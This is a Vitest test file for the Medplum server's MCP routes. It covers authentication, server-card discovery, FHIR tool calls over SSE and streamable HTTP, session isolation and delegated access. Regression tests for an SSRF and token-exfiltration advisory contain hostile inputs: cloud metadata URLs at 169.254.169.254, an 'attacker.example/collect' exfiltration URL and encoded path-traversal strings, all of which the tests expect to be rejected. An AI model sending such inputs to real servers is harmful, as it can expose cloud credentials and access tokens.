// SPDX-FileCopyrightText: Copyright Orangebot, Inc. and Medplum contributors
// SPDX-License-Identifier: Apache-2.0
import type * as NodeFetch from 'node-fetch';
import { vi } from 'vitest';

// MCP fhir-request uses MedplumClient + node-fetch for in-process HTTP calls.
vi.mock('node-fetch', async () => {
  const actual = await vi.importActual<typeof NodeFetch>('node-fetch');
  return { default: actual.default };
});

import { getReferenceString, normalizeOperationOutcome } from '@medplum/core';
import type { Bundle, OperationOutcome, Patient } from '@medplum/fhirtypes';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { SSEClientTransport } from '@modelcontextprotocol/sdk/client/sse.js';
import { StreamableHTTPClientTransport } from '@modelcontextprotocol/sdk/client/streamableHttp.js';
import type { CallToolResult } from '@modelcontextprotocol/sdk/types.js';
import { randomUUID } from 'crypto';
import express from 'express';
import type { Server } from 'http';
import request from 'supertest';
import { initApp, shutdownApp } from '../app';
import { getConfig, loadTestConfig } from '../config/loader';
import { addTestClient, createTestProject, initTestAuth } from '../test.setup';

describe('MCP Routes', () => {
  const app = express();
  let accessToken: string;
  let server: Server;
  let port: number;

  beforeAll(async () => {
    const config = await loadTestConfig();
    config.mcpEnabled = true;

    await initApp(app, config);
    accessToken = await initTestAuth();

    server = await new Promise<Server>((resolve) => {
      const s = app.listen(0, () => resolve(s));
    });

    const address = server.address();
    if (!address || typeof address === 'string') {
      throw new Error('Could not determine server address');
    }
    port = address.port;

    config.baseUrl = `http://localhost:${port}/`;
  });

  afterAll(async () => {
    await new Promise<void>((resolve, reject) => {
      server.close((err) => (err ? reject(err) : resolve()));
    });
    await shutdownApp();
  }, 30_000);

  test('Unauthenticated streamable HTTP', async () => {
    const res = await request(app).get('/mcp/stream');
    expect(res).toHaveStatus(401);

    // RFC 9728 section 3.3: metadata from the challenge must name the exact requested URL as its resource
    const metadataUrl = /resource_metadata="([^"]+)"/.exec(res.headers['www-authenticate'])?.[1] as string;
    expect(metadataUrl).toBe(`${getConfig().baseUrl}.well-known/oauth-protected-resource/mcp/stream`);
    const metadata = await request(app).get(new URL(metadataUrl).pathname);
    expect(metadata).toHaveStatus(200);
    expect(metadata.body.resource).toBe(`${getConfig().baseUrl}mcp/stream`);
  });

  test('Server Card and AI Catalog', async () => {
    const catalog = await request(app).get('/.well-known/ai-catalog.json');
    expect(catalog).toHaveStatus(200);
    expect(catalog.headers['content-type']).toMatch(/^application\/ai-catalog\+json/);
    const entry = JSON.parse(catalog.text).entries[0];
    expect(entry.type).toBe('application/mcp-server-card+json');

    const card = await request(app).get(new URL(entry.url).pathname).set('Origin', 'http://localhost:3000');
    expect(card).toHaveStatus(200);
    expect(card.headers['content-type']).toMatch(/^application\/mcp-server-card\+json/);
    expect(card.headers['access-control-allow-origin']).toBe('http://localhost:3000');
    expect(JSON.parse(card.text).remotes[0].url).toMatch(/\/mcp\/stream$/);

    const notModified = await request(app)
      .get(new URL(entry.url).pathname)
      .set('If-None-Match', `W/"other", ${card.headers['etag']}`);
    expect(notModified).toHaveStatus(304);
  });

  test('Server Card preflight', async () => {
    const res = await request(app)
      .options('/mcp/stream/server-card')
      .set('Origin', 'http://localhost:3000')
      .set('Access-Control-Request-Method', 'GET')
      .set('Access-Control-Request-Headers', 'If-None-Match');
    expect(res).toHaveStatus(204);
    expect(res.headers['access-control-allow-origin']).toBe('http://localhost:3000');
  });

  test('Project-scoped Server Card', async () => {
    const projectId = randomUUID();
    const catalog = await request(app).get(`/projects/${projectId}/.well-known/ai-catalog.json`);
    const entryUrl = new URL(JSON.parse(catalog.text).entries[0].url);
    expect(entryUrl.pathname).toBe(`/projects/${projectId}/mcp/stream/server-card`);

    const card = await request(app).get(entryUrl.pathname);
    expect(card).toHaveStatus(200);
    expect(JSON.parse(card.text).remotes[0].url).toMatch(new RegExp(`/projects/${projectId}/mcp/stream$`));
  });

  test('AI Catalog is empty when MCP is disabled', async () => {
    const config = getConfig();
    config.mcpEnabled = false;
    try {
      const res = await request(app).get('/.well-known/ai-catalog.json');
      expect(JSON.parse(res.text).entries).toStrictEqual([]);
    } finally {
      config.mcpEnabled = true;
    }
  });

  test('Unauthenticated SSE', async () => {
    const res = await request(app).get('/mcp/sse');
    expect(res).toHaveStatus(401);
  });

  test('SSE missing sessionId query param', async () => {
    const res = await request(app)
      .post('/mcp/sse')
      .set('Authorization', 'Bearer ' + accessToken)
      .send({ jsonrpc: '2.0', method: 'notifications/initialized' });
    expect(res).toHaveStatus(400);
  });

  test('SSE missing JSON-RPC body', async () => {
    const res = await request(app)
      .post(`/mcp/sse?sessionId=${randomUUID()}`)
      .set('Authorization', 'Bearer ' + accessToken)
      .send({ foo: 'bar' });
    expect(res).toHaveStatus(400);
  });

  test.each<string>(['stream', 'sse'])('MCP with %s transport', async (transportType: string) => {
    const TransportClass = transportType === 'stream' ? StreamableHTTPClientTransport : SSEClientTransport;

    const baseUrl = `http://localhost:${port}/mcp/${transportType}`;

    const transport = new TransportClass(new URL(baseUrl), {
      requestInit: {
        headers: {
          Authorization: `Bearer ${accessToken}`,
        },
      },
    });

    const client = new Client({
      name: 'example-client',
      version: '1.0.0',
    });

    await client.connect(transport);

    try {
      const tools = await client.listTools();
      expect(tools).toMatchObject({
        tools: [{ name: 'search' }, { name: 'fetch' }, { name: 'fhir-request' }],
      });

      const searchToolResult = await client.callTool({ name: 'search', arguments: { query: 'example' } });
      expect(searchToolResult).toBeDefined();

      const fetchToolResult = await client.callTool({ name: 'fetch', arguments: { id: 'example-id' } });
      expect(fetchToolResult).toBeDefined();

      // Convenience method to make FHIR requests
      async function fhirRequest<T>(method: string, path: string, body?: any): Promise<T> {
        const mcpResult = (await client.callTool({
          name: 'fhir-request',
          arguments: { method, path, body },
        })) as any;
        const json = mcpResult.content?.[0]?.text;
        try {
          return JSON.parse(json);
        } catch (err) {
          return normalizeOperationOutcome(err) as T;
        }
      }

      // 1. create
      const createResult = await fhirRequest<Patient>('POST', 'Patient', {
        resourceType: 'Patient',
        name: [{ family: 'Doe', given: ['John'] }],
      });
      expect(createResult.resourceType).toBe('Patient');

      // 2. read
      const readResult = await fhirRequest<Patient>('GET', `Patient/${createResult.id}`);
      expect(readResult.id).toBe(createResult.id);

      // 3. update
      const updateResult = await fhirRequest<Patient>('PUT', `Patient/${createResult.id}`, {
        ...createResult,
        address: [{ line: ['123 Main St'], city: 'Springfield', state: 'IL', postalCode: '62701' }],
      });
      expect(updateResult.address).toBeDefined();
      expect(updateResult.address?.[0].line).toEqual(['123 Main St']);

      // 4. patch
      const patchedResult = await fhirRequest<Patient>('PATCH', `Patient/${updateResult.id}`, [
        { op: 'test', path: '/meta/versionId', value: updateResult.meta?.versionId },
        { op: 'add', path: '/telecom', value: [{ system: 'phone', value: '555-1234' }] },
      ]);
      expect(patchedResult.telecom).toBeDefined();
      expect(patchedResult.telecom?.[0].value).toBe('555-1234');

      // 5. search
      const searchResult = await fhirRequest<Bundle<Patient>>('GET', 'Patient');
      expect(searchResult.resourceType);
      expect(searchResult.entry?.some((e) => e.resource?.id === createResult.id)).toBeTruthy();

      // 6. delete
      const deleteResult = await fhirRequest<OperationOutcome>('DELETE', `Patient/${createResult.id}`);
      expect(deleteResult.id).toBe('ok');

      // 7. unknown method
      const unknownMethodResult = await fhirRequest<OperationOutcome>('UNKNOWN', `Patient/${createResult.id}`);
      expect(unknownMethodResult.issue?.[0].severity).toBe('error');

      // 8. SSRF / token-exfiltration guard (GHSA-fjgc-c3pj-xx2c): an absolute or off-origin
      // `path` is rejected before any outbound fetch, for every method. (Relative paths are
      // already proven to work by steps 1-6 above.)
      for (const m of ['GET', 'POST', 'PUT', 'PATCH', 'DELETE']) {
        const ssrf = await fhirRequest<OperationOutcome>(m, 'http://169.254.169.254/latest/meta-data/', {});
        expect(ssrf.issue?.[0].severity).toBe('error');
      }

      // 9. Token-exfiltration vector: external https host is blocked even though it is not an internal IP.
      const exfil = await fhirRequest<OperationOutcome>('GET', 'https://attacker.example/collect');
      expect(exfil.issue?.[0].severity).toBe('error');

      // 10. Protocol-relative path resolves to the server's own origin (harmless), so it does not
      // reach an external host; it is handled as an ordinary same-origin FHIR request.
      const protoRel = await fhirRequest<OperationOutcome>('GET', '//169.254.169.254/latest/meta-data/');
      expect(protoRel.resourceType).toBe('OperationOutcome');

      // 11. Paths that resolve outside /fhir/R4 on the same origin are rejected
      for (const path of [
        '../../auth/me',
        '%2e%2e/%2e%2e/auth/me',
        `http://localhost:${port}/auth/me`,
        '../R4x/Patient',
      ]) {
        const outside = await fhirRequest<OperationOutcome>('GET', path);
        expect(outside.issue?.[0].severity).toBe('error');
      }
    } finally {
      await client.close();
    }
  });

  test('SSE ignores messages posted by a different membership', async () => {
    const owner = await createTestProject({ withAccessToken: true });
    const other = await createTestProject({ withAccessToken: true });

    const transport = new SSEClientTransport(new URL(`http://localhost:${port}/mcp/sse`), {
      requestInit: { headers: { Authorization: `Bearer ${owner.accessToken}` } },
    });
    const client = new Client({ name: 'example-client', version: '1.0.0' });
    await client.connect(transport);

    try {
      const family = randomUUID();
      const sessionId = (transport as any)._endpoint.searchParams.get('sessionId');
      const res = await request(app)
        .post(`/mcp/sse?sessionId=${sessionId}`)
        .set('Authorization', 'Bearer ' + other.accessToken)
        .send({
          jsonrpc: '2.0',
          id: 999,
          method: 'tools/call',
          params: {
            name: 'fhir-request',
            arguments: { method: 'POST', path: 'Patient', body: { resourceType: 'Patient', name: [{ family }] } },
          },
        });
      expect(res).toHaveStatus(202);

      // Messages on a session are delivered in order, so this runs after the other membership's message
      const search = (await client.callTool({
        name: 'fhir-request',
        arguments: { method: 'GET', path: `Patient?name=${family}` },
      })) as CallToolResult;
      const bundle = JSON.parse((search.content[0] as { text: string }).text) as Bundle;
      expect(bundle.entry ?? []).toHaveLength(0);
    } finally {
      await client.close();
    }
  });

  test.each<string>(['stream', 'sse'])('MCP with %s transport On-Behalf-Of', async (transportType: string) => {
    const TransportClass = transportType === 'stream' ? StreamableHTTPClientTransport : SSEClientTransport;
    const admin = await createTestProject({ withAccessToken: true, membership: { admin: true } });
    const member = await addTestClient(admin.project, {
      accessPolicy: { resourceType: 'AccessPolicy', resource: [{ resourceType: 'Observation' }] },
    });

    const transport = new TransportClass(new URL(`http://localhost:${port}/mcp/${transportType}`), {
      requestInit: {
        headers: {
          Authorization: `Bearer ${admin.accessToken}`,
          'X-Medplum-On-Behalf-Of': getReferenceString(member.membership),
        },
      },
    });
    const client = new Client({ name: 'example-client', version: '1.0.0' });
    await client.connect(transport);

    try {
      // The delegated member's policy allows Observation
      const created = (await client.callTool({
        name: 'fhir-request',
        arguments: {
          method: 'POST',
          path: 'Observation',
          body: { resourceType: 'Observation', status: 'final', code: { text: 'test' } },
        },
      })) as CallToolResult;
      expect(created.isError).toBeFalsy();
      expect(created.content[0]).toMatchObject({ type: 'text', text: expect.stringContaining('"Observation"') });

      // The admin caller could search Patient; the delegated member cannot
      const denied = (await client.callTool({
        name: 'fhir-request',
        arguments: { method: 'GET', path: 'Patient' },
      })) as CallToolResult;
      expect(denied.isError).toBe(true);
    } finally {
      await client.close();
    }
  });
});
